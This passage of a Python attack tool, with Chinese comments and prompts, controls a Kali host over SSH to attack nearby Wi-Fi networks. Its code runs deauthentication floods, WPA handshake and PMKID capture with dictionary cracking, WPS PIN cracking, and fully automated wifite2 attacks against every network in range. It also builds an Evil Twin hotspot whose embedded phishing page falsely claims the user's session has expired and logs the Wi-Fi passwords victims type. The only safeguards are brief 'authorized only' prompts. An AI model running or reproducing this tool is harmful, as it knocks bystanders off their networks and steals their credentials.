          f"（{chosen['kind']}，驱动 {chosen['driver'] or '未知'}）")

    if not usb:
        print("  [提示] 未发现 USB 外接网卡，已退回使用该网卡。")

    return True


def switch_adapter():
    """默认在 USB 网卡上，需要时才手动换。"""

    global selected_interface, monitor_interface

    if not ensure_ssh():
        return

    list_interfaces()

    if not interfaces:
        return

    usb = [x for x in interfaces if x["kind"] == "USB外接"]
    default = usb[0]["name"] if usb else interfaces[0]["name"]

    if default.endswith("mon"):
        default = default[:-3]

    print(f"\n  默认使用：{default}（直接回车沿用）")

    choice = input("  输入序号更换网卡，回车使用默认：").strip()

    if not choice:
        selected_interface = default
    else:
        try:
            index = int(choice) - 1
            if not 0 <= index < len(interfaces):
                print("  无效序号。")
                return
            name = interfaces[index]["name"]
            selected_interface = name[:-3] if name.endswith("mon") else name
        except ValueError:
            print("  请输入数字。")
            return

    if monitor_interface:
        stop_monitor_mode(quiet=True)

    monitor_interface = None

    print(f"\n  当前网卡：{selected_interface}")
    print("  下次攻击时会自动开启监听模式。")


def ensure_ssh():
    if not ssh_connected:
        print("请先连接 Kali。")
        return False
    return True


def ensure_adapter_and_monitor():
    """保证有网卡并且已经进入监听模式，全部自动完成。"""

    global monitor_interface

    if not selected_interface:
        if not auto_select_adapter():
            return False

    if not monitor_interface:
        existing = detect_monitor_interface()
        if existing:
            monitor_interface = existing
            print(f"  沿用已存在的监听网卡：{monitor_interface}")
        else:
            start_monitor_mode()

    return bool(monitor_interface)


def choose_target():
    """展示扫描结果并让用户选一个目标。"""

    global selected_network, target_authorized

    show_wifi_list()

    while True:

        choice = input("\n  想攻击哪个？输入序号（0 取消）：").strip()

        if choice == "0":
            return False

        try:
            index = int(choice) - 1
        except ValueError:
            print("  请输入数字。")
            continue

        if not 0 <= index < len(wifi_networks):
            print("  序号超出范围。")
            continue

        selected_network = wifi_networks[index]
        target_authorized = False

        print("\n========== 目标 ==========\n")

        render_table(
            ["项目", "内容"],
            [
                ["SSID", selected_network["ssid"]],
                ["BSSID", selected_network["bssid"]],
                ["频段", selected_network["band"]],
                ["信道", selected_network["channel"]],
                ["加密", selected_network["security"]],
                ["信号", selected_network["signal"] or "?"],
                ["客户端", selected_network["clients"]],
            ],
            ["<", "<"]
        )

        if selected_network["security"].upper().startswith("WPA3"):
            print("\n  [提示] WPA3 目标：传统握手包 + 字典爆破大概率无效。")

        return confirm_authorized()


def prepare_target():
    """攻击前的统一准备，用户只需要选目标。"""

    if not ensure_ssh():
        return False

    if not ensure_adapter_and_monitor():
        return False

    if wifi_networks:
        choice = input(
            f"\n  已有 {len(wifi_networks)} 个扫描结果，"
            f"回车直接使用，r 重新扫描："
        ).strip().lower()

        if choice != "r":
            return choose_target()

    print(f"\n  正在自动扫描附近 Wi-Fi（{SCAN_SECONDS} 秒）...")
    scan_wifi(SCAN_SECONDS)

    if not wifi_networks:
        print("\n  没有扫描到 Wi-Fi，请检查 USB 网卡或换个位置。")
        return False

    return choose_target()


# =====================================================
# 攻击模块 A：反认证断网攻击
# =====================================================

def attack_deauth():

    if not require_authorized():
        return

    target = selected_network
    bssid = target["bssid"]
    channel = target["channel"]
    mon = monitor_interface

    print("\n========== 反认证断网攻击 ==========\n")

    if not lock_channel(channel):
        print("\n  [失败] 网卡无法锁定到目标信道，deauth 不会生效。")
        return

    print(f"  已锁定信道：{channel}（网卡 {mon}）")

    client = input("\n  要踢的客户端 MAC（留空=踢该网络全部客户端）：").strip()

    if client and client.count(":") != 5:
        print("  客户端 MAC 格式错误。")
        return

    duration = input("  持续秒数（0 = 一直踢，Ctrl+C 停止）[0]：").strip() or "0"

    try:
        seconds = int(duration)
    except ValueError:
        seconds = 0

    # -D 关闭「AP 不在本信道」的检查，-0 0 表示无限连发
    args = f"-0 {'0' if seconds == 0 else '10'} -D -a {bssid}"
    if client:
        args += f" -c {client}"

    cmd = f"aireplay-ng {args} {mon}"

    loop = cmd if seconds == 0 else f"while true; do {cmd}; sleep 1; done"

    if not start_job("deauth", loop):
        return

    attack_results["deauth"] = {
        "ssid": target["ssid"],
        "bssid": bssid,
        "channel": channel,
        "client": client or "broadcast",
        "started": now(),
        "duration": "unlimited" if seconds == 0 else seconds
    }

    print("\n  [运行中] 正在持续发送 deauth 帧，Ctrl+C 停止。\n")

    start_time = time.time()

    try:
        while True:

            if not job_alive("deauth"):
                print("\n  [中断] deauth 进程已退出。")
                break

            sent = read_job_log("deauth", 300).count("Sending")

            elapsed = int(time.time() - start_time)
            print(f"  已持续 {elapsed}s ｜ 已发送 {sent} 组 deauth 帧 ｜ Ctrl+C 停止",
                  end="\r", flush=True)

            if seconds and elapsed >= seconds:
                print("\n\n  已达到设定时长。")
                break

            time.sleep(2)

    except KeyboardInterrupt:
        print("\n\n  用户中断。")

    stop_job("deauth")

    tail = read_job_log("deauth", 20)

    if tail:
        print("\n---------- aireplay-ng 输出 ----------")
        print(tail)

    sent_total = tail.count("Sending")

    if sent_total == 0:
        print("\n  [诊断] 没有发出任何 deauth 帧，常见原因：")
        if "No such BSSID" in tail:
            print("   * 抓不到该 BSSID 的 beacon（MAC 随机化热点 / 距离太远 / 信道不支持）")
        if "but the AP uses channel" in tail:
            print("   * 信道不匹配，请重新扫描后选该 AP 实际信道的目标")
        print("   * 目标可能启用了 802.11w 管理帧保护（PMF），deauth 会被忽略")
        print("   * 网卡驱动不支持注入，可先执行：sudo airmon-ng check kill")
    else:
        print(f"\n  共发送 {sent_total} 组 deauth 帧。")
        print("  若客户端仍在线，说明对方启用了 PMF（802.11w）或已漫游到其他 AP。")

    attack_results["deauth"]["stopped"] = now()
    print("\n  反认证攻击已停止。")


# =====================================================
# 攻击模块 B：抓握手包 + 字典爆破
# =====================================================

def ensure_wordlist():

    rc, out = remote_root("echo SSH_OK")

    if "SSH_OK" not in out:
        print("\n[失败] SSH 执行命令失败，请检查与 Kali 的连接。")
        return None

    rc, out = remote_root(f"test -f {WORDLIST} && echo YES || echo NO")
    if "YES" in out:
        return WORDLIST

    print(f"\n未找到 {WORDLIST}，尝试自动解压 rockyou.txt.gz ...")

    rc, out = remote_root(f"test -f {WORDLIST_GZ} && echo YES || echo NO")
    if "YES" not in out:
        print("[失败] Kali 上没有 rockyou 字典。")
        print("请执行：sudo apt install wordlists && "
              "sudo gunzip /usr/share/wordlists/rockyou.txt.gz")
        return None

    rc, out = remote_root(f"gunzip -f {WORDLIST_GZ} && chmod 644 {WORDLIST}")
    if rc != 0:
        print("[失败] 解压字典失败：", out)
        return None

    print("[成功] 字典已就绪：", WORDLIST)
    return WORDLIST


def count_handshake(cap_path):
    """返回 cap 文件中抓到的握手包数量。"""

    rc, out = remote_root(f"aircrack-ng {cap_path} 2>/dev/null")
    matches = re.findall(r"WPA \((\d+) handshake", out)
    if not matches:
        return 0
    return max(int(x) for x in matches)


def attack_handshake():

    if not require_authorized():
        return

    target = selected_network
    bssid = target["bssid"]
    channel = target["channel"]
    mon = monitor_interface

    print("\n========== 抓取 WPA 握手包 ==========\n")
    print("目标 SSID ：", target["ssid"])
    print("目标 BSSID：", bssid)
    print("信道      ：", channel)
    print("已知客户端：", target["clients"])

    print("\n流程：airodump-ng 监听 -> aireplay-ng 反认证触发重连 -> 抓四次握手")
    print("提示：目标必须有客户端在线并重连，否则抓不到握手包。")

    max_wait = 90

    wordlist = ensure_wordlist()
    if not wordlist:
        return

    prefix = f"{WORK_DIR}/hs/{bssid.replace(':', '')}"

    execute_remote(f"rm -f {prefix}*", True, timeout=20)

    dump_cmd = (f"airodump-ng -c {channel} --bssid {bssid} "
                f"-w {prefix} {mon}")

    if not start_job("hsdump", dump_cmd):
        return

    print("\n[1/4] airodump-ng 已开始监听，等待 5 秒...")
    time.sleep(5)

    if target["security"].upper().startswith("WPA3"):
        print("\n[提示] WPA3 目标通常抓不到可爆破的握手包，仍会尝试。")

    print("[2/4] 发送反认证包，触发客户端重连...")

    deauth_cmd = f"aireplay-ng -0 10 -D -a {bssid} {mon}"

    cap_file = f"{prefix}-01.cap"
    found = 0
    waited = 0

    try:
        while waited < max_wait:

            remote_root(deauth_cmd, timeout=60)
            print(f"      已发送反认证包                 （{waited}s）")

            for _ in range(10):
                time.sleep(1)
                waited += 1
                found = count_handshake(cap_file)
                if found:
                    break
                if not job_alive("hsdump"):
                    break

            if found:
                break

            if not job_alive("hsdump"):
                print("\n[错误] airodump-ng 已退出，请检查监听网卡。")
                print(read_job_log("hsdump", 20))
                break

    except KeyboardInterrupt:
        print("\n用户中断抓包。")
        found = count_handshake(cap_file)

    stop_job("hsdump")

    if not found:
        print("\n[失败] 未抓到 WPA 握手包。")
        print("可能原因：")
        print("  1. 目标没有客户端在线（看扫描结果里的客户端数量）")
        print("  2. 客户端离得太远，收不到重连帧")
        print("  3. 目标为 WPA3 / 启用了 802.11w 管理帧保护")
        print(f"\n抓包文件保留在：{cap_file}")
        return

    print(f"\n[3/4] 抓包成功，握手包数量：{found}")

    print(f"[4/4] 开始字典爆破：{wordlist}")
    print("      速度取决于 CPU 性能与字典大小，请耐心等待...\n")

    crack_cmd = f"aircrack-ng -w {wordlist} -b {bssid} {cap_file}"
    rc, out = remote_root(crack_cmd, timeout=3600)

    password = None
    match = re.search(r"KEY FOUND!\s*\[\s*(.*?)\s*\]", out)
    if match:
        password = match.group(1)

    if password:
        print("=" * 60)
        print("  爆破成功！")
        print(f"  SSID    ：{target['ssid']}")
        print(f"  BSSID   ：{bssid}")
        print(f"  密码    ：{password}")
        print("=" * 60)
        attack_results["handshake"] = {
            "bssid": bssid,
            "ssid": target["ssid"],
            "handshake": found,
            "password": password,
            "wordlist": wordlist,
            "time": now()
        }
    else:
        print("爆破结束，字典内未命中密码。")
        print("\n---------- aircrack-ng 输出 ----------")
        print(out[-1500:])
        attack_results["handshake"] = {
            "bssid": bssid,
            "ssid": target["ssid"],
            "handshake": found,
            "password": None,
            "wordlist": wordlist,
            "time": now()
        }


# =====================================================
# 攻击模块 E：WPS PIN 破解 (reaver)
# =====================================================

def attack_wps():

    if not require_authorized():
        return

    target = selected_network
    bssid = target["bssid"]
    channel = target["channel"]
    mon = monitor_interface

    print("\n========== WPS PIN 破解 ==========\n")
    print("目标 SSID ：", target["ssid"])
    print("目标 BSSID：", bssid)
    print("信道      ：", channel)

    # 先检查 reaver 是否安装
    rc, out = remote_root("which reaver 2>/dev/null || echo MISSING")
    if "MISSING" in out:
        print("[提示] Kali 未安装 reaver，正在自动安装...")
        remote_root("apt install -y reaver 2>&1 | tail -3", timeout=120)
        rc, out = remote_root("which reaver 2>/dev/null || echo MISSING")
        if "MISSING" in out:
            print("[失败] reaver 安装失败，请手动执行：sudo apt install reaver")
            return

    # 先扫一下 WPS 状态
    print("\n[1/3] 检测目标 WPS 状态...")
    rc, out = remote_root(
        f"wash -i {mon} -c {channel} 2>&1 | head -20"
    )

    if bssid.upper() not in (out or "").upper():
        print("  目标未开启 WPS，或 wash 未检测到。")
        print("  仍会尝试 reaver 直接连接（有些 AP 不广播 WPS 信息）。")
        print("\n  wash 输出：")
        print(out or "  (无输出)")
    else:
        print("  目标支持 WPS。")

    duration = input("\n  运行时长（分钟）[15]：").strip() or "15"
    try:
        minutes = max(1, int(duration))
    except ValueError:
        minutes = 15

    print(f"\n[2/3] 启动 reaver（{minutes} 分钟）...")
    print("  reaver 会尝试所有常见 PIN，破解后直接显示 WPA 密码。")
    print("  注意：部分路由器有 PIN 锁，多次失败后会停止响应。\n")

    reaver_cmd = (
        f"timeout {minutes * 60} reaver -i {mon} "
        f"-b {bssid} -c {channel} -vv -L -N"
    )

    rc, out = remote_root(reaver_cmd, timeout=minutes * 60 + 30)

    print("\n[3/3] reaver 输出：\n")
    print((out or "")[-2000:])

    # 解析结果
    pin_found = re.search(r"PIN\s*:\s*(\d{4}\.\d{4})", out or "")
    psk_found = re.search(r"WPA\s+PSK\s*:\s*(.+?)\s*$", out or "", re.M)

    if psk_found:
        password = psk_found.group(1).strip()
        print("\n" + "=" * 60)
        print("  WPS 破解成功！")
        print(f"  SSID  ：{target['ssid']}")
        print(f"  BSSID ：{bssid}")
        print(f"  PIN   ：{pin_found.group(1) if pin_found else '未知'}")
        print(f"  密码  ：{password}")
        print("=" * 60)

        attack_results["wps"] = {
            "bssid": bssid,
            "ssid": target["ssid"],
            "pin": pin_found.group(1) if pin_found else None,
            "password": password,
            "time": now()
        }
    else:
        print("\n  reaver 运行结束，未获取到密码。")
        print("  可能原因：")
        print("  1. 目标不支持 WPS 或已关闭")
        print("  2. 路由器启用了 WPS PIN 锁（多次失败后拒绝连接）")
        print("  3. 信号太弱，超时")
        print("  4. 尝试更长时间或换 Pixie Dust 模式（加 -K 参数）")


# =====================================================
# 攻击模块 F：wifite2 全自动
# =====================================================

def attack_wifite():

    global target_authorized

    if not ssh_connected:
        print("请先连接 Kali。")
        return

    if not monitor_interface:
        print("监听网卡未就绪。")
        return

    if not target_authorized:
        print("  [仅限自有网络或已获书面授权的测试范围]")
        answer = input("  输入 YES 确认对周围网络进行全自动攻击：").strip()
        if answer != "YES":
            print("已取消。")
            return
        target_authorized = True

    mon = monitor_interface

    print("\n========== wifite2 全自动攻击 ==========\n")
    print("wifite2 会自动扫描所有 WPA2/WPS 网络，")
    print("轮流尝试：握手包抓取 -> PMKID -> WPS PIN。")
    print("全程无人值守，破解到密码会自动保存。\n")

    # 检查 wifite 是否安装
    rc, out = remote_root("which wifite 2>/dev/null || echo MISSING")
    if "MISSING" in out:
        print("[提示] Kali 未安装 wifite2，正在自动安装...")
        remote_root("apt install -y wifite 2>&1 | tail -3", timeout=120)
        rc, out = remote_root("which wifite 2>/dev/null || echo MISSING")
        if "MISSING" in out:
            print("[失败] wifite2 安装失败，请手动执行：sudo apt install wifite")
            return

    wordlist = ensure_wordlist()
    if not wordlist:
        return

    duration = input("\n  运行时长（分钟）[20]：").strip() or "20"
    try:
        minutes = max(1, int(duration))
    except ValueError:
        minutes = 20

    print(f"\n  启动 wifite2（{minutes} 分钟）...")
    print("  按 Ctrl+C 提前停止。\n")

    # wifite2 需要 tty 来执行 `stty size`，SSH 非交互终端会报错，
    # 用 `script` 命令分配一个伪终端解决。
    wifite_cmd = (
        f"timeout {minutes * 60} script -qec "
        f"\"wifite -i {mon} --dict {wordlist} --kill -mac -p 90\" /dev/null "
        f"2>&1"
    )

    try:
        rc, out = remote_root(wifite_cmd, timeout=minutes * 60 + 30)
    except KeyboardInterrupt:
        print("\n  用户中断。")
        return

    print("\n---------- wifite2 输出 ----------\n")
    print((out or "")[-3000:])

    # 解析破解结果
    keys = re.findall(
        r"((?:[0-9A-F]{2}:){5}[0-9A-F]{2}).*?key\s*[:=]\s*([^\s\n]+)",
        out or "", re.I)

    if keys:
        print("\n" + "=" * 60)
        print(f"  wifite2 破解到 {len(keys)} 个密码！")
        for bssid, pwd in keys:
            print(f"  {bssid}  ->  {pwd}")
        print("=" * 60)

        attack_results["wifite"] = {
            "cracked": [{"bssid": b, "password": p} for b, p in keys],
            "time": now()
        }
    else:
        print("\n  wifite2 运行结束，本轮未破解到密码。")
        print("  可以增加运行时间，或手动对特定目标用菜单 1/2/5。")


# =====================================================
# 攻击模块 C：PMKID 无客户端抓取
# =====================================================

def attack_pmkid():

    if not require_authorized():
        return

    target = selected_network
    bssid = target["bssid"]
    channel = target["channel"]
    mon = monitor_interface

    print("\n========== PMKID 抓取 ==========\n")
    print("目标 SSID ：", target["ssid"])
    print("目标 BSSID：", bssid)
    print("\nPMKID 不需要客户端在线，直接从路由器取 RSN 信息。")

    lock_channel(channel)

    seconds = 60

    wordlist = ensure_wordlist()
    if not wordlist:
        return

    out_dir = f"{WORK_DIR}/pmkid"
    pcapng = f"{out_dir}/dump.pcapng"
    hash_file = f"{out_dir}/pmkid.hc22000"

    execute_remote(f"rm -f {out_dir}/*", True, timeout=20)

    print(f"\n[1/3] hcxdumptool 抓取中，持续 {seconds} 秒...")

    execute_remote(f"echo {bssid} > {out_dir}/filter.txt")

    rc, out = remote_root(
        f"timeout {seconds} hcxdumptool -i {mon} -o {pcapng} "
        f"--enable_status=1 --filterlist_ap={out_dir}/filter.txt "
        f"--filtermode=2",
        timeout=seconds + 60
    )

    print("[2/3] 转换为 hashcat 22000 格式...")

    rc, out = remote_root(f"hcxpcapngtool -o {hash_file} {pcapng}")

    rc, size_text = remote_root(f"stat -c %s {hash_file} 2>/dev/null || echo 0")

    try:
        size = int(size_text.strip().splitlines()[-1])
    except (ValueError, IndexError):
        size = 0

    if size == 0:
        print("\n[失败] 未抓到 PMKID。")
        print("可能原因：")
        print("  1. 路由器不支持 PMKID / 已关闭该特性")
        print("  2. 目标 AP 未发出关联响应帧")
        print("  3. 需要更长抓取时间")
        if out.strip():
            print("\n---------- 工具输出 ----------")
            print(out[-1000:])
        return

    rc, count_text = remote_root(f"wc -l < {hash_file}")
    print(f"[成功] 已提取哈希：{count_text.strip()} 条")

    print(f"\n[3/3] hashcat 爆破（CPU 模式，可能较慢）...")
    print("      字典：", wordlist)
    print("      按 Ctrl+C 可中断爆破（哈希已保存，可稍后手动跑）\n")

    potfile = f"{out_dir}/hashcat.potfile"

    crack_cmd = (f"hashcat -m 22000 {hash_file} {wordlist} "
                 f"--force --quiet --potfile-path {potfile} "
                 f"--status --status-timer=10")

    try:
        rc, out = remote_root(crack_cmd, timeout=3600)
    except KeyboardInterrupt:
        print("\n爆破被中断。哈希文件保留在：", hash_file)
        return

    rc, shown = remote_root(f"hashcat -m 22000 {hash_file} "
                               f"--show --potfile-path {potfile} "
                               f"--quiet")

    lines = [x for x in shown.splitlines() if ":" in x]

    known_ssid = target["ssid"]

    if lines:
        print("=" * 60)
        print("  PMKID 爆破成功！")
        for line in lines:
            pwd = line.rsplit(":", 1)[-1]
            print(f"  SSID：{known_ssid}")
            print(f"  BSSID：{bssid}")
            print(f"  密码：{pwd}")
        print("=" * 60)

        attack_results["pmkid"] = {
            "bssid": bssid,
            "ssid": known_ssid,
            "hash_file": hash_file,
            "passwords": [x.rsplit(":", 1)[-1] for x in lines],
            "time": now()
        }
    else:
        print("爆破结束，字典内未命中密码。")
        print("哈希文件：", hash_file)
        if out.strip():
            print("\n---------- hashcat 输出 ----------")
            print(out[-1200:])

        attack_results["pmkid"] = {
            "bssid": bssid,
            "ssid": known_ssid,
            "hash_file": hash_file,
            "passwords": [],
            "time": now()
        }


# =====================================================
# 攻击模块 D：Evil Twin 钓鱼热点
# =====================================================

PORTAL_SCRIPT = r'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import http.server
import urllib.parse
import datetime

LOG_FILE = "/tmp/ack/evil/creds.txt"
VISIT_FILE = "/tmp/ack/evil/visits.txt"

PAGE = """<!doctype html>
<html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Wi-Fi 安全认证</title>
<style>
body{margin:0;font-family:-apple-system,"Segoe UI",Arial,sans-serif;
background:#f4f6f8;display:flex;align-items:center;justify-content:center;
min-height:100vh}
.card{background:#fff;width:340px;padding:28px;border-radius:12px;
box-shadow:0 8px 30px rgba(0,0,0,.08)}
h2{margin:0 0 6px;font-size:18px;color:#1a1a1a}
p{font-size:13px;color:#666;line-height:1.6}
input{width:100%;box-sizing:border-box;padding:11px 12px;margin:8px 0 16px;
border:1px solid #d8dde3;border-radius:8px;font-size:14px;outline:none}
input:focus{border-color:#2c7be5}
button{width:100%;padding:11px;border:0;border-radius:8px;background:#2c7be5;
color:#fff;font-size:14px;font-weight:600;cursor:pointer}
.tip{margin-top:14px;font-size:12px;color:#98a2b3}
</style></head>
<body><div class="card">
<h2>Wi-Fi 安全认证</h2>
<p>检测到网络会话已过期，请输入 Wi-Fi 密码以恢复上网。</p>
<form method="post" action="/login">
<input type="password" name="password" placeholder="请输入 Wi-Fi 密码"
autocomplete="off" required>
<button type="submit">连接</button>
</form>
<div class="tip">该热点由网络管理员维护</div>
</div></body></html>"""


class Handler(http.server.BaseHTTPRequestHandler):

    def _send(self, body, code=200):
        data = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(data)

    def _log_visit(self):
        try:
            with open(VISIT_FILE, "a", encoding="utf-8") as f:
                f.write("%s\t%s\t%s\n" % (
                    datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    self.client_address[0], self.path))
        except OSError:
            pass

    def do_GET(self):
        self._log_visit()

        path = self.path.lower()

        # 各系统的联网检测地址：返回 302 跳转认证页，
        # 让 Android / iOS / Windows 判定「需要登录」并自动弹窗
        probes = ("generate_204", "gen_204", "connecttest", "ncsi",
                  "hotspot-detect", "canonical", "success", "redirect")

        if any(k in path for k in probes):
            self.send_response(302)
            self.send_header("Location", "http://10.0.0.1/")
            self.send_header("Content-Length", "0")
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            return

        self._send(PAGE)

    def do_POST(self):
        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = 0
        raw = self.rfile.read(length).decode("utf-8", "replace")
        form = urllib.parse.parse_qs(raw)
        pwd = (form.get("password") or [""])[0].strip()
        client = self.client_address[0]

        # 空提交（系统探针 / 没输密码就提交）不记入捕获文件，
        # 只记到 visits，避免和真实捕获混淆
        if not pwd:
            with open(VISIT_FILE, "a", encoding="utf-8") as vf:
                vf.write("%s\t%s\t(空提交)\n" % (
                    datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    client))
        else:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write("%s\t%s\t%s\n" % (
                    datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    client, pwd))
        self._send("<html><head><meta charset='utf-8'></head><body "
                   "style='font-family:sans-serif;text-align:center;"
                   "padding-top:80px'><h3>密码错误</h3><p>请重新输入"
                   "</p><a href='/'>返回</a></body></html>")

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    try:
        http.server.HTTPServer(("0.0.0.0", 80), Handler).serve_forever()
    except PermissionError:
        print("需要 root 权限监听 80 端口")
'''


def evil_twin_cleanup():

    for name in ("portal", "dnsmasq", "airbase"):
        stop_job(name, quiet=True)

    execute_remote(
        "iptables -t nat -D PREROUTING -i at0 -p tcp --dport 80 "
        "-j DNAT --to-destination 10.0.0.1:80 2>/dev/null; "
        "sysctl -w net.ipv4.ip_forward=0 >/dev/null 2>&1; "
        "ip addr flush dev at0 2>/dev/null; ip link set at0 down 2>/dev/null",
        True, timeout=30
    )


def get_evil_creds():
    """读取 Kali 上记录的钓鱼凭证。"""

    _, out = remote_root(f"cat {WORK_DIR}/evil/creds.txt 2>/dev/null")

    rows = []
    for line in (out or "").splitlines():
        if not line.strip():
            continue
        parts = line.split("\t")
        if len(parts) >= 3:
            rows.append([parts[0], parts[1], parts[-1]])

    return rows


def get_evil_clients():
    """当前关联到假热点的客户端。"""

    _, out = remote_root("iw dev at0 station dump 2>/dev/null")
    return re.findall(r"Station ([0-9a-fA-F:]{17})", out or "")


def view_evil_results(save=True):
    """随时查看 / 导出钓鱼结果。"""

    if not ensure_ssh():
        return

    rows = get_evil_creds()

    if not rows:
        print("\n  还没有捕获到任何凭证。")
        print("  请确认：假热点已启动，客户端已连接并提交过密码。")
        return

    print("\n========== Evil Twin 捕获结果 ==========\n")
    render_table(["时间", "客户端 IP", "输入的密码"], rows, ["<", "<", "<"])

    if save:
        path = os.path.join(
            os.path.dirname(os.path.abspath(__file__)),
            "evil_twin_creds_" + datetime.now().strftime("%Y%m%d_%H%M%S") + ".txt"
        )
        with open(path, "w", encoding="utf-8") as f:
            f.write("时间\t客户端IP\t密码\n")
            for row in rows:
                f.write("\t".join(row) + "\n")
        print("\n  已导出到本地：", path)


def attack_evil_twin():

    if not require_authorized():
        return

    target = selected_network
    ssid = target["ssid"]
    channel = target["channel"]
    mon = monitor_interface

    print("\n========== Evil Twin 钓鱼热点 ==========\n")
    print("仿冒 SSID：", ssid)
    print("信道     ：", channel)
    print("监听网卡 ：", mon)

    print("""
原理：
  1. airbase-ng 用同一 SSID 起一个更强的假热点
  2. dnsmasq 下发 IP，并把所有域名解析劫持到本机
  3. 客户端弹出「Wi-Fi 密码失效」页面，输入框内容被记录
注意：目标客户端若直连假热点，会短暂失去真实网络。
""")

    confirm = input("\n  搭建假热点？(y/N)：").strip().lower()

    if confirm not in ("y", "yes"):
        return

    evil_dir = f"{WORK_DIR}/evil"

    execute_remote(f"mkdir -p {evil_dir} && "
                   f"cat > {evil_dir}/portal.py <<'PYEOF'\n"
                   + PORTAL_SCRIPT +
                   "\nPYEOF\nchmod 755 " + f"{evil_dir}/portal.py")

    rc, out = remote_root(f"test -f {evil_dir}/portal.py && echo OK")
    if "OK" not in out:
        print("[失败] 上传钓鱼页面脚本失败。")
        return

    # 清掉上一次的旧结果，避免和新捕获混在一起
    execute_remote(f"rm -f {evil_dir}/creds.txt {evil_dir}/visits.txt",
                   True, timeout=20)

    execute_remote(f"cat > {evil_dir}/dnsmasq.conf <<'EOF'\n"
                   "interface=at0\n"
                   "bind-interfaces\n"
                   "except-interface=lo\n"
                   "dhcp-range=10.0.0.10,10.0.0.100,8h\n"
                   "dhcp-option=3,10.0.0.1\n"
                   "dhcp-option=6,10.0.0.1\n"
                   "address=/#/10.0.0.1\n"
                   "no-resolv\n"
                   "log-queries\n"
                   "log-dhcp\n"
                   f"EOF\nchmod 644 {evil_dir}/dnsmasq.conf")

    execute_remote("systemctl stop dnsmasq 2>/dev/null; "
                   "systemctl stop hostapd 2>/dev/null", True, timeout=20)

    print("\n[1/4] 启动伪造热点 (airbase-ng)...")

    if not start_job("airbase",
                     f"airbase-ng -e {q(ssid)} -c {channel} -P -v {mon}"):
        return

    time.sleep(5)

    if not job_alive("airbase"):
        print("[失败] airbase-ng 启动失败：")
        print(read_job_log("airbase", 30))
        return

    print("[2/4] 配置 at0 网卡与 NAT ...")

    rc, out = remote_root(
        "ip link set at0 up; sleep 1; ip addr add 10.0.0.1/24 dev at0; "
        "sysctl -w net.ipv4.ip_forward=1; "
        # 排除本机流量，避免 DNAT 循环（手机访问 10.0.0.1 时会打向本机，
        # 再被这条规则 DNAT 回 10.0.0.1:80，形成死循环导致连不上）
        "iptables -t nat -A PREROUTING -i at0 -p tcp --dport 80 "
        "! -d 10.0.0.1 -j DNAT --to-destination 10.0.0.1:80"
    )
    print(out if out else "      at0 = 10.0.0.1/24")

    print("[3/4] 启动 DHCP / DNS 劫持 (dnsmasq)...")

    if not start_job("dnsmasq", f"dnsmasq -C {evil_dir}/dnsmasq.conf --no-daemon"):
        evil_twin_cleanup()
        return

    time.sleep(2)

    print("[4/4] 启动钓鱼认证页面 (portal.py)...")

    if not start_job("portal", f"python3 {evil_dir}/portal.py"):
        evil_twin_cleanup()
        return

    print("""
================================================================
  假热点已上线
================================================================""")
    print(f"  仿冒 SSID ：{ssid}")
    # 启动自检：at0 / DHCP / DNS / HTTP 缺一不可
    rc, check = remote_root(
        "ip -4 addr show at0 2>/dev/null | grep inet || echo MISSING_AT0; "
        "ss -tln 2>/dev/null | grep ':80 ' || echo MISSING_HTTP; "
        "ss -uln 2>/dev/null | grep ':53 ' || echo MISSING_DNS"
    )

    print("\n  组件自检：")
    print("   ", "at0=10.0.0.1" if "MISSING_AT0" not in check else "at0 未配置！")
    print("   ", "认证页 80 端口已监听" if "MISSING_HTTP" not in check
          else "80 端口未监听（页面打不开）")
    print("   ", "DNS 53 端口已监听" if "MISSING_DNS" not in check
          else "DNS 未监听（域名不会被劫持）")

    # 模拟手机从假热点访问一个普通网址，验证能不能被劫持到认证页
    rc, probe = remote_root(
        "curl -s -o /dev/null -w '%{http_code}' --max-time 4 "
        "http://neverssl.com/ -m 5 2>/dev/null || echo FAIL"
    )
    print("   ", f"网页劫持测试 = {probe.strip()}"
          if probe.strip().isdigit() else "网页劫持测试 = FAIL")
    if probe.strip() == "200":
        print("      （说明任意 http 网址都会落到认证页，手机连热点后开任意网页即可）")
    elif probe.strip() == "302":
        print("      （被 302 跳到认证页，手机连热点后应能自动弹窗）")

    print("""
================================================================
  假热点已上线（开放网络，无密码）
================================================================""")
    print(f"  仿冒 SSID ：{ssid}")
    print("  网关      ：10.0.0.1")

    print("""
  ★★★ 认证页面链接，连上假热点后打开 ★★★

        http://10.0.0.1

    任意 http 网址都会被劫持到这个页面，例如 http://wifi.com
""")
    print("""  ── 使用步骤 ──────────────────────────────────────
  1. 手机 Wi-Fi 列表连接这个同名热点（开放，无密码）
  2. 正常情况下会自动弹出认证窗口
  3. 没有自动弹窗就手动打开上面的链接 http://10.0.0.1
  4. 输入密码提交，这里立刻打印捕获结果

  手机端注意：
   * 提示「无法访问互联网」时选「保持连接」
   * 暂时关闭移动数据 / 智能网络切换，防止自动切走
   * 连的是加密原 AP 时客户端不会自动过来，需手动连接
────────────────────────────────────────────────────
""")

    print("  等待客户端连接，按 Ctrl+C 结束攻击。\n")

    seen = 0
    seen_visits = 0
    seen_clients = set()
    start_time = time.time()

    try:
        while True:

            for name in ("airbase", "dnsmasq", "portal"):
                if not job_alive(name):
                    print(f"\n[警告] {name} 已退出：")
                    print(read_job_log(name, 20))
                    raise KeyboardInterrupt

            for mac in get_evil_clients():
                if mac not in seen_clients:
                    seen_clients.add(mac)
                    print(f"\n  [接入] 客户端已连上假热点：{mac}")

            rc, creds = remote_root(
                f"cat {evil_dir}/creds.txt 2>/dev/null")

            lines = [x for x in creds.splitlines() if x.strip()]

            if len(lines) > seen:
                for line in lines[seen:]:
                    print("\n  [捕获] ============================")
                    print("    时间  ：", line.split("\t")[0])
                    print("    客户端：", line.split("\t")[1])
                    print("    密码  ：", line.split("\t")[-1])
                    print("  ====================================\n")
                seen = len(lines)

